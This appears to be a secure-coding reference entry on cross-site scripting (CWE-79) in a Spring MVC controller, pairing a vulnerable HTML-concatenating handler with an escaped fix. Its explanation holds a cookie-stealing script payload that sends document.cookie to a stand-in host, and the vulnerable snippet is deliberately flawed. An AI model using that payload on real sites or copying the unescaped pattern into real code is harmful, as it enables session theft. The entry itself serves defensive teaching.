# CWE-79
applicability: native
context: Spring MVC

## Vulnerable
```java
@RestController
public class GreetingController {

    @GetMapping(value = "/greet", produces = MediaType.TEXT_HTML_VALUE)
    public String greet(@RequestParam String name) {
>>>         return "<h1>Hello, " + name + "!</h1>";
    }
}
```

## Secure
```java
import org.springframework.web.util.HtmlUtils;

@RestController
public class GreetingController {

    @GetMapping(value = "/greet", produces = MediaType.TEXT_HTML_VALUE)
    public String greet(@RequestParam String name) {
+++         return "<h1>Hello, " + HtmlUtils.htmlEscape(name) + "!</h1>";
    }
}

// Better: return a Thymeleaf view and use th:text="${name}" (escaped automatically).
// Avoid th:utext with user data.
```

## Why
The handler builds HTML by string concatenation. `?name=<script>fetch('//evil.example?c='+document.cookie)</script>` runs in the victim's browser.

## Fix
`HtmlUtils.htmlEscape` encodes HTML metacharacters. Template engines like Thymeleaf escape `th:text` by default, which is the more robust approach.
